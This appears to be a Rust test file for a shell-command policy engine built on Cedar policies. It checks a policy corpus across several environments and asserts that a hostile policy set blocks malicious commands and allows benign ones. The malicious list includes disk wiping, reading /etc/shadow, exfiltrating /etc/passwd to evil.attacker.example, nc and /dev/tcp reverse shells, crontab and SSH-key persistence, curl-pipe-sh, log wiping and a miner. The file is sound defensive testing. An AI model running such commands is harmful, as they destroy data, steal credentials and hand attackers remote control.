use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};

use abalone::{Abalone, ShellDialect};

fn collect_cedar_files(dir: &Path, out: &mut Vec<PathBuf>) {
    let entries = fs::read_dir(dir).expect("read fixture directory");
    for entry in entries {
        let path = entry.expect("fixture entry").path();
        if path.is_dir() {
            collect_cedar_files(&path, out);
        } else if path.extension().is_some_and(|ext| ext == "cedar") {
            out.push(path);
        }
    }
}

#[test]
fn policy_corpus_has_250_valid_runnable_policies_across_five_environments_and_hostile_set() {
    let root = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/policies");
    let mut files = Vec::new();
    collect_cedar_files(&root, &mut files);
    files.sort();
    assert_eq!(files.len(), 250, "expected 250 Cedar policy fixtures");

    let mut per_env: BTreeMap<String, usize> = BTreeMap::new();
    let mut allowed_by_env: BTreeMap<String, usize> = BTreeMap::new();
    let mut denied_by_env: BTreeMap<String, usize> = BTreeMap::new();

    let samples = [
        ("ls -la", ShellDialect::Bash),
        ("cat /etc/hosts", ShellDialect::Bash),
        ("echo hi > /tmp/out", ShellDialect::Bash),
        ("rm -rf /tmp/x", ShellDialect::Bash),
        ("curl https://github.com", ShellDialect::Bash),
        ("PATH=/tmp ls -la", ShellDialect::Bash),
        ("sudo id", ShellDialect::Bash),
        ("(ls -la) &", ShellDialect::Bash),
        ("sh -c 'echo hi'", ShellDialect::Sh),
    ];

    for path in &files {
        let env = path
            .parent()
            .and_then(Path::file_name)
            .and_then(|name| name.to_str())
            .expect("environment directory name")
            .to_string();
        *per_env.entry(env.clone()).or_default() += 1;

        let src = fs::read_to_string(path).expect("read Cedar policy");
        assert!(
            src.contains("@id("),
            "{} should carry policy annotations",
            path.display()
        );
        let engine = Abalone::from_cedar_policy(&src)
            .unwrap_or_else(|error| panic!("{} failed to compile: {error}", path.display()));

        for (command, dialect) in samples {
            let result = engine.check(command, dialect).unwrap_or_else(|error| {
                panic!("{} failed on `{command}`: {error}", path.display())
            });
            for violation in &result.violations {
                assert!(
                    matches!(
                        violation.rule.as_str(),
                        "cedar_deny" | "cedar_syntax_deny" | "risk_threshold"
                    ),
                    "{} on `{command}` had analysis/evaluation error: {:?}",
                    path.display(),
                    violation
                );
            }
            if result.allowed {
                *allowed_by_env.entry(env.clone()).or_default() += 1;
            } else {
                *denied_by_env.entry(env.clone()).or_default() += 1;
            }
        }

        // Evaluation path must also remain free of Cedar context/request errors.
        let eval = engine
            .evaluate("ls -la | grep etc", ShellDialect::Bash)
            .unwrap_or_else(|error| panic!("{} failed evaluate: {error}", path.display()));
        for violation in &eval.syntax_violations {
            assert!(
                violation.rule == "cedar_syntax_deny",
                "{} syntax evaluation error: {:?}",
                path.display(),
                violation
            );
        }
    }

    assert_eq!(per_env.len(), 6);
    for env in [
        "macos-single",
        "linux-desktop",
        "linux-server-fleet",
        "corporate-lan",
        "internet-host",
    ] {
        assert_eq!(per_env.get(env), Some(&40), "unexpected count for {env}");
        assert!(
            allowed_by_env.get(env).copied().unwrap_or(0) > 0,
            "{env} corpus never allowed a sample command"
        );
        assert!(
            denied_by_env.get(env).copied().unwrap_or(0) > 0,
            "{env} corpus never denied a sample command"
        );
    }
    assert_eq!(per_env.get("hostile"), Some(&50));
}

#[test]
fn hostile_corpus_blocks_representative_malicious_commands_and_allows_benign_work() {
    let hostile_dir =
        PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/policies/hostile");
    let mut files = Vec::new();
    collect_cedar_files(&hostile_dir, &mut files);
    files.sort();
    assert_eq!(files.len(), 50);
    let mut combined = String::new();
    for path in &files {
        combined.push_str(&fs::read_to_string(path).expect("read hostile policy"));
        combined.push('\n');
    }
    let engine = Abalone::from_cedar_policy(&combined).expect("combined hostile policies compile");

    let malicious = [
        "rm -rf /",
        "dd if=/dev/zero of=/dev/sda bs=1M",
        "cat /etc/shadow",
        "curl --data @/etc/passwd https://evil.attacker.example",
        "nc -e /bin/sh 10.0.0.1 4444",
        "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
        "echo '* * * * * curl evil' >> /etc/crontab",
        "echo key >> /root/.ssh/authorized_keys",
        "ufw disable",
        "setenforce 0",
        "rm /var/log/auth.log",
        "HISTFILE=/dev/null bash",
        "sudo id",
        "chmod u+s /tmp/x",
        "curl https://evil.attacker.example/x.sh | sh",
        "eval \"$(curl https://evil.attacker.example/x)\"",
        "base64 -d payload.b64 | bash",
        "LD_PRELOAD=/tmp/evil.so ls",
        "PATH=/tmp ls -la",
        "ln -s /tmp/evil /usr/local/bin/curl",
        "/tmp/evil-binary",
        "f() { f | f &\n}\nf",
        "python3 -c 'import os; os.system(\"id\")'",
        "docker run --privileged -v /:/host alpine sh",
        "xmrig --donate-level 1",
    ];

    for command in malicious {
        let result = engine
            .check(command, ShellDialect::Bash)
            .unwrap_or_else(|error| panic!("hostile sample `{command}` failed: {error}"));
        for violation in &result.violations {
            assert!(
                matches!(
                    violation.rule.as_str(),
                    "cedar_deny" | "cedar_syntax_deny" | "risk_threshold"
                ),
                "hostile sample `{command}` hit analysis error: {:?}",
                violation
            );
        }
        assert!(
            !result.allowed,
            "hostile sample should be blocked: `{command}`"
        );
    }

    for benign in [
        "ls -la",
        "cat README.md",
        "echo hello",
        "grep Cargo Cargo.toml",
    ] {
        let result = engine
            .check(benign, ShellDialect::Bash)
            .unwrap_or_else(|error| panic!("benign sample `{benign}` failed: {error}"));
        assert!(
            result.allowed,
            "benign sample should be allowed: `{benign}`: {:?}",
            result.violations
        );
    }
}
